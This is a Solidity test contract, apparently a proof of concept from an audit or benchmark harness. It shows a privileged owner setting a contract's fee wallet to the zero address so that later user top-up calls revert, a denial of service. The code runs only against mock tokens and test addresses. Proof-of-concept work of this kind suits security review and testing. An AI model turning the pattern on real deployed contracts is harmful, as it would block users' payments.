// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9012_L09_r1 is ExhibitHarness {
    address constant ATTACKER_OWNER = address(0xA77AC);
    address constant VICTIM1 = address(0x1001);
    address constant VICTIM2 = address(0x1002);

    MockERC20 token2;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _victim(VICTIM1);
        _victim(VICTIM2);
        _attacker(ATTACKER_OWNER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setup();

        vm.prank(VICTIM1);
        bool okBefore = _probe(
            "userTopUp",
            address(blueprint),
            abi.encodeWithSelector(blueprint.userTopUp.selector, address(mockToken), 100e18)
        );
        assertTrue(okBefore, "before probe failed");

        _attack();

        vm.prank(VICTIM2);
        bool okAfter = _probe(
            "userTopUp",
            address(blueprint),
            abi.encodeWithSelector(blueprint.userTopUp.selector, address(mockToken), 100e18)
        );
        assertFalse(okAfter, "after probe should revert");

        _triggerToken2();
    }

    function _setup() private {
        mockToken.mint(VICTIM1, 1000e18);
        mockToken.mint(VICTIM2, 1000e18);

        vm.prank(VICTIM1);
        mockToken.approve(address(blueprint), type(uint256).max);
        vm.prank(VICTIM2);
        mockToken.approve(address(blueprint), type(uint256).max);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setFeeCollectionWalletAddress(address(0xBEEF));

        blueprint.transferOwnership(ATTACKER_OWNER);
    }

    function _attack() private {
        vm.prank(ATTACKER_OWNER);
        blueprint.setFeeCollectionWalletAddress(address(0));
        assertEq(blueprint.feeCollectionWalletAddress(), address(0), "fee wallet not zero");

        token2 = new MockERC20();
        vm.prank(ATTACKER_OWNER);
        blueprint.addPaymentAddress(address(token2));
        vm.prank(ATTACKER_OWNER);
        blueprint.setCreateAgentTokenCost(address(token2), 100e18);

        assertTrue(blueprint.paymentAddressEnableMp(address(token2)), "token2 not enabled");
        assertEq(
            blueprint.paymentOpCostMp(address(token2), blueprint.CREATE_AGENT_OP()),
            100e18,
            "cost not set"
        );
    }

    function _triggerToken2() private {
        token2.mint(VICTIM2, 1000e18);
        vm.prank(VICTIM2);
        token2.approve(address(blueprint), type(uint256).max);

        vm.prank(VICTIM2);
        vm.expectRevert();
        blueprint.userTopUp(address(token2), 100e18);
    }
}
